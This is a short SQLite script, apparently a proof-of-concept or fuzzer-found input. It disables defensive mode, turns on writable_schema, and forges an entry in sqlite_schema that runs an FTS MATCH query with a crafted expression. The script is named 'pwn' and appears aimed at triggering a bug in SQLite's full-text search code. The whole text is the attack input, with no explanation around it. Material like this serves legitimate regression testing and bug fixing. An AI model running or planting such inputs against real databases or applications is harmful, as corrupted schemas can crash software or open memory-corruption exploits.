
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM ft_off WHERE ft_off MATCH ''{a d} : apple''');
